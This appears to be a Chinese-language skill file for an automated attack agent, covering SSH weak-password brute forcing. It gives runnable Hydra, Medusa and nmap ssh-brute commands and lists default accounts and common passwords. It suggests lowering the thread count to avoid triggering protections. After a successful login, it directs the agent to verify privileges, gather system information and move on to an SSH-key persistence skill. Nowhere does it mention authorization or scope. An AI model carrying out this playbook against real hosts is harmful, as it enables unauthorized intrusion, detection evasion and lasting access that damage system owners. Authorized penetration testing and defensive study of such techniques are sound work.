---
name: ssh_brute_force
description: 在nmap发现目标22端口开放且服务为SSH后，使用Hydra/Medusa进行弱口令爆破
---

# SSH 弱口令爆破

## 功能

对目标SSH服务进行弱口令/字典爆破，获取SSH登录凭据。

## 平台兼容性

| 平台 | 兼容性 | 工具 |
|------|--------|------|
| Linux | ✅ 原生支持 | hydra, medusa, ncrack |
| Windows | ✅ 支持 | WSL内hydra, 或 putty/pscp |
| macOS | ✅ 原生支持 | hydra |

## 漏洞信息

- **漏洞类型**: 弱口令/默认口令
- **常见账号**: `root`, `admin`, `test`, `ubuntu`, `vagrant`
- **常见弱口令**: `123456`, `password`, `root`, `admin`, `12345`, `toor`, `ubuntu`

## 前置条件

- 目标 22 端口开放
- 服务识别为 SSH
- 已有用户名字典和弱口令字典

## 使用步骤

### 步骤 1: 快速验证服务

```bash
nc -zv {target_ip} 22
# 或
nmap -p22 --script ssh-brute {target_ip}
```

### 步骤 2: 使用 Hydra 爆破

```bash
# 指定用户名+密码字典
hydra -l root -P /usr/share/wordlists/top1000.txt ssh://{target_ip}

# 用户名字典+密码字典
hydra -L /usr/share/wordlists/users.txt -P /usr/share/wordlists/top1000.txt ssh://{target_ip}

# 指定线程数（避免触发防护）
hydra -l root -P passwords.txt -t 4 ssh://{target_ip}
```

### 步骤 3: 使用 Medusa 爆破

```bash
medusa -h {target_ip} -u root -P passwords.txt -M ssh
```

## 输出格式

```
[22][ssh] host: 192.168.1.100   login: root   password: admin123
```

## 成功标志

- Hydra/Medusa 输出 `[22][ssh] host: ... login: ... password: ...`
- 返回状态码 0 且找到至少一个凭据

## 验证成功后动作

1. 使用 `ssh root@{target_ip}` 登录验证
2. 执行 `id` / `whoami` 确认权限
3. 使用 `info_collect_basic` 收集系统信息

## 关联 Skill

- `nmap_fast`: 发现开放22端口
- `info_collect_basic`: 登录后系统信息收集
- `persistence_ssh_key`: SSH Key权限维持
